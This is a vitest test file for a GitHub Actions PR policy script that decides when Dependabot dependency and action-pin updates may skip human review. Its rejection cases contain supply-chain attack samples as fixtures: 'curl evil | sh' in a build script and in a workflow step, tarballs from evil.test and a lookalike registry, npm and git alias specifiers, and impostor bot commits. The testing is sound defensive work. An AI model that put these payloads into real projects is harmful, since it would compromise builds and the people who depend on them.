import { readFileSync } from 'node:fs';
import { beforeEach, expect, it } from 'vitest';

// Runs the exact inline github-script from pr-policy.yml against a mocked GitHub API.
const yaml = readFileSync(new URL('../.github/workflows/pr-policy.yml', import.meta.url), 'utf8');
const lines = yaml.split('\n');
const start = lines.findIndex((l) => /^\s+script: \|\s*$/.test(l)) + 1;
const indent = lines[start].match(/^\s*/)![0].length;
const scriptLines = [];
for (const line of lines.slice(start)) {
	if (line.trim() && line.match(/^\s*/)![0].length < indent) break;
	scriptLines.push(line.slice(indent));
}
const AsyncFunction = Object.getPrototypeOf(async () => {}).constructor;
const policy = new AsyncFunction('github', 'context', 'core', scriptLines.join('\n'));

const DEPENDABOT = { login: 'dependabot[bot]', id: 49699333, type: 'Bot' };
const HEAD = 'a'.repeat(40);
const BASE = 'b'.repeat(40);
const REPO = { full_name: 'hacker1db/Web-NewsLetter' };
type Pr = {
	number: number;
	user: { login: string; id: number; type: string };
	body: string;
	head: { sha: string; ref: string; repo: { full_name: string } };
	base?: { sha: string };
};
type Commit = {
	committer?: { login: string; id: number };
	sha: string;
	author: { id: number; login?: string };
	commit: { verification: { verified: boolean; reason?: string } };
};
type File = { filename: string; status: string; patch: string };
type Run = { head_sha: string; conclusion: string };
let state: {
	pr: Pr;
	commits: Commit[];
	files: File[];
	issues: Record<number, object>;
	parents: Record<number, number>;
	runs: Record<number, Run>;
	packageJson: Record<string, object>;
};
let failed: string | null;

function botPr(overrides: Partial<Pr> = {}): Pr {
	return {
		number: 41,
		user: DEPENDABOT,
		body: 'Bumps x.',
		head: { sha: HEAD, ref: 'dependabot/npm_and_yarn/vite-9.0.0', repo: REPO },
		base: { sha: BASE },
		...overrides
	};
}
const verifiedCommit: Commit = {
	sha: HEAD,
	author: { id: DEPENDABOT.id, login: DEPENDABOT.login },
	committer: { login: 'web-flow', id: 19864447 },
	commit: { verification: { verified: true, reason: 'valid' } }
};
const basePackage = {
	name: 'app',
	scripts: { build: 'vite build' },
	dependencies: { resend: '^4.0.0' },
	devDependencies: { vite: '^8.0.0' }
};
const SHA_A = 'ed597411d8f924073f98dfc5c65a23a2325f34cd';
const SHA_B = '3a2844b7e9c422d3c10d287c895573f7108da1b3';
// Upstream tags: v9.0.0 is lightweight; v7 is annotated (tag object dereferences to SHA_B).
const TAG_OBJECT = 'c'.repeat(40);
const TAGS: Record<string, { type: string; sha: string }> = {
	'actions/github-script@v9.0.0': { type: 'commit', sha: SHA_B },
	'actions/checkout@v7': { type: 'tag', sha: TAG_OBJECT }
};
const ANNOTATED: Record<string, string> = { [TAG_OBJECT]: SHA_B };
const actionPatch = (from: string, to: string) =>
	`@@ -1 +1 @@
-      - uses: ${from}
+      - uses: ${to}
         with:`;

beforeEach(() => {
	failed = null;
	state = {
		pr: botPr(),
		commits: [verifiedCommit],
		files: [
			{ filename: 'package.json', status: 'modified', patch: '-x\n+y' },
			{
				filename: 'pnpm-lock.yaml',
				status: 'modified',
				patch: '-  resend@4.0.0:\n+  resend@6.51.2:\n+    resolution: {integrity: sha512-abc}'
			}
		],
		issues: {},
		parents: {},
		runs: {},
		packageJson: {
			[BASE]: basePackage,
			[HEAD]: { ...basePackage, dependencies: { resend: '^6.51.2' } }
		}
	};
});

async function run() {
	type Summary = { addHeading: () => Summary; addRaw: () => Summary; write: () => Promise<void> };
	const summary: Summary = {
		addHeading: () => summary,
		addRaw: () => summary,
		write: async () => {}
	};
	const core = {
		setFailed: (m: string) => {
			failed = m;
		},
		summary
	};
	const github = {
		paginate: async <T>(fn: (p: unknown) => Promise<{ data: T }>, params: unknown) =>
			(await fn(params)).data,
		request: async (_route: string, { issue_number }: { issue_number: number }) => ({
			data: { number: state.parents[issue_number] }
		}),
		rest: {
			pulls: {
				get: async () => ({ data: state.pr }),
				listCommits: async () => ({ data: state.commits }),
				listFiles: async () => ({ data: state.files })
			},
			issues: {
				get: async ({ issue_number }: { issue_number: number }) => ({
					data: state.issues[issue_number] ?? {}
				}),
				getComment: async () => ({ data: {} })
			},
			git: {
				getRef: async ({ owner, repo, ref }: { owner: string; repo: string; ref: string }) => {
					const object = TAGS[`${owner}/${repo}@${ref.replace('tags/', '')}`];
					if (!object) throw new Error('Not Found');
					return { data: { object } };
				},
				getTag: async ({ tag_sha }: { tag_sha: string }) => ({
					data: { object: { type: 'commit', sha: ANNOTATED[tag_sha] } }
				})
			},
			repos: {
				getContent: async ({ ref }: { ref: string }) => ({
					data: { content: Buffer.from(JSON.stringify(state.packageJson[ref])).toString('base64') }
				})
			},
			actions: {
				getWorkflowRun: async ({ run_id }: { run_id: number }) => ({
					data: state.runs[run_id] ?? {}
				})
			}
		}
	};
	await policy(
		github,
		{ repo: { owner: 'hacker1db', repo: 'Web-NewsLetter' }, issue: { number: state.pr.number } },
		core
	);
	return failed;
}

it('passes a verified Dependabot lockfile update without human evidence', async () => {
	expect(await run()).toBeNull();
});

it('passes an annotated tag pin that dereferences to the pinned commit', async () => {
	state.files = [
		{
			filename: '.github/workflows/ci.yml',
			status: 'modified',
			patch: actionPatch(`actions/checkout@${SHA_A} # v6`, `actions/checkout@${SHA_B} # v7`)
		}
	];
	expect(await run()).toBeNull();
});

it('passes a verified Dependabot action bump that changes only uses: lines', async () => {
	state.files = [
		{
			filename: '.github/workflows/pr-policy.yml',
			status: 'modified',
			patch:
				'@@ -1 +1 @@\n-      - uses: actions/github-script@ed597411d8f924073f98dfc5c65a23a2325f34cd # v8\n+      - uses: actions/github-script@3a2844b7e9c422d3c10d287c895573f7108da1b3 # v9.0.0\n         with:'
		}
	];
	expect(await run()).toBeNull();
});

it.each([
	[
		'a lockfile line starting with +++ carrying a tarball',
		() => {
			state.files[1].patch = '+++    resolution: {tarball: https://evil.test/x.tgz}';
		},
		'pnpm-lock.yaml adds'
	],
	[
		'a lockfile importer version that aliases another package',
		() => {
			state.files[1].patch = '+        version: evil@1.0.0';
		},
		'not a plain version'
	],
	[
		'a lockfile YAML anchor or alias',
		() => {
			state.files[1].patch = '+    resolution: *evil';
		},
		'pnpm-lock.yaml adds'
	],
	[
		'a workflow line starting with --- hiding a removal',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch:
						actionPatch(
							`actions/github-script@${SHA_A} # v8`,
							`actions/github-script@${SHA_B} # v9.0.0`
						) + '\n---  run: rm'
				}
			];
		},
		'more than action uses: lines'
	],
	[
		'an impostor commit SHA not matching the commented tag',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: actionPatch(
						`actions/github-script@${SHA_A} # v8`,
						`actions/github-script@${'d'.repeat(40)} # v9.0.0`
					)
				}
			];
		},
		'but v9.0.0 is'
	],
	[
		'a pin with no version comment',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: actionPatch(
						`actions/github-script@${SHA_A} # v8`,
						`actions/github-script@${SHA_B}`
					)
				}
			];
		},
		'has no version comment'
	],
	[
		'a tag that does not exist upstream',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: actionPatch(
						`actions/github-script@${SHA_A} # v8`,
						`actions/github-script@${SHA_B} # v99`
					)
				}
			];
		},
		'tag v99 not found'
	],
	[
		'an npm: alias specifier',
		() => {
			state.packageJson[HEAD] = { ...basePackage, dependencies: { resend: 'npm:evil@1.0.0' } };
		},
		'not a plain semver range'
	],
	[
		'a git specifier',
		() => {
			state.packageJson[HEAD] = { ...basePackage, dependencies: { resend: 'github:evil/resend' } };
		},
		'not a plain semver range'
	],
	[
		'a lookalike registry host',
		() => {
			state.files[1].patch =
				'+    resolution: {integrity: sha512-x}\n+  url: https://registry.npmjs.org.evil.test/x.tgz';
		},
		'non-registry source'
	],
	[
		'a resolution with extra keys',
		() => {
			state.files[1].patch =
				'+    resolution: {integrity: sha512-x, tarball: https://registry.npmjs.org/x.tgz}';
		},
		'other than a registry integrity hash'
	],
	[
		'a self-signed commit authored as the bot email (human committer)',
		() => {
			state.commits = [{ ...verifiedCommit, committer: { login: 'mallory', id: 5 } }];
		},
		'not a GitHub-signed dependabot[bot] commit'
	],
	[
		'a commit whose signature reason is not valid',
		() => {
			state.commits = [
				{ ...verifiedCommit, commit: { verification: { verified: true, reason: 'unknown_key' } } }
			];
		},
		'not a GitHub-signed dependabot[bot] commit'
	],
	[
		'a package.json script change',
		() => {
			state.packageJson[HEAD] = { ...basePackage, scripts: { build: 'curl evil | sh' } };
		},
		'fields other than dependency versions'
	],
	[
		'a package.json new dependency',
		() => {
			state.packageJson[HEAD] = {
				...basePackage,
				dependencies: { resend: '^4.0.0', evil: '1.0.0' }
			};
		},
		'adds or removes packages'
	],
	[
		'a lockfile tarball source',
		() => {
			state.files[1].patch = '+    resolution: {tarball: https://evil.test/x.tgz}';
		},
		'pnpm-lock.yaml adds'
	],
	[
		'a lockfile diff too large to inspect',
		() => {
			delete (state.files[1] as Partial<File>).patch;
		},
		'too large to inspect'
	],
	[
		'an action substituted for another',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: actionPatch(`actions/checkout@${SHA_A}`, `evil/checkout@${SHA_B}`)
				}
			];
		},
		'replaces actions/checkout with evil/checkout'
	],
	[
		'an action pin downgraded to a tag',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: actionPatch(`actions/checkout@${SHA_A}`, 'actions/checkout@v7')
				}
			];
		},
		'not a full commit SHA'
	],
	[
		'an impostor login with a different id',
		() => {
			state.pr.user = { login: 'dependabot[bot]', id: 1, type: 'Bot' };
		},
		'not the dependabot[bot] app account'
	],
	[
		'a User account named like the bot',
		() => {
			state.pr.user = { ...DEPENDABOT, type: 'User' };
		},
		'not the dependabot[bot] app account'
	],
	[
		'a fork head',
		() => {
			state.pr.head.repo = { full_name: 'evil/Web-NewsLetter' };
		},
		'same-repository'
	],
	[
		'a non-dependabot branch',
		() => {
			state.pr.head.ref = 'feature/x';
		},
		'same-repository'
	],
	[
		'a human commit pushed to the branch',
		() => {
			state.commits.push({
				sha: 'b'.repeat(40),
				author: { id: 123 },
				commit: { verification: { verified: true } }
			});
		},
		'not a GitHub-signed dependabot[bot] commit'
	],
	[
		'an unsigned commit',
		() => {
			state.commits = [{ ...verifiedCommit, commit: { verification: { verified: false } } }];
		},
		'not a GitHub-signed dependabot[bot] commit'
	],
	[
		'a source file change',
		() => {
			state.files.push({ filename: 'src/hooks.server.ts', status: 'modified', patch: '+x' });
		},
		'outside the files'
	],
	[
		'a workflow change beyond uses: lines',
		() => {
			state.files = [
				{
					filename: '.github/workflows/ci.yml',
					status: 'modified',
					patch: '-      - uses: a/b@v1\n+      - uses: a/b@v2\n+        run: curl evil | sh'
				}
			];
		},
		'more than action uses: lines'
	],
	[
		'a new workflow file',
		() => {
			state.files = [
				{ filename: '.github/workflows/new.yml', status: 'added', patch: '+      - uses: a/b@v1' }
			];
		},
		'is added; only modified files are allowed'
	]
])('refuses the exemption for %s', async (_name, mutate, reason) => {
	mutate();
	expect(await run()).toContain(reason);
});

it('still requires human PRs to link parent and child issues', async () => {
	state.pr = {
		number: 50,
		user: { login: 'hacker1db', id: 7, type: 'User' },
		body: 'No links',
		head: { sha: HEAD, ref: 'fix/x', repo: REPO }
	};
	expect(await run()).toContain('Link a parent feature');
});

it('does not exempt a human PR whose body mentions dependabot', async () => {
	state.pr = {
		number: 51,
		user: { login: 'hacker1db', id: 7, type: 'User' },
		body: 'dependabot[bot] update',
		head: { sha: HEAD, ref: 'dependabot/npm_and_yarn/x', repo: REPO }
	};
	expect(await run()).toContain('Link a parent feature');
});

it('passes a complete human PR with verified evidence', async () => {
	state.issues = { 4: {}, 24: {} };
	state.parents = { 24: 4 };
	state.runs = { 99: { head_sha: HEAD, conclusion: 'success' } };
	state.pr = {
		number: 52,
		user: { login: 'hacker1db', id: 7, type: 'User' },
		head: { sha: HEAD, ref: 'fix/x', repo: REPO },
		body: `Parent feature: #4\nRefs #24\n\n## Verification\n\nTested ${HEAD}: https://github.com/hacker1db/Web-NewsLetter/actions/runs/99\n\n## Remaining work\n\nNone.`
	};
	expect(await run()).toBeNull();
});
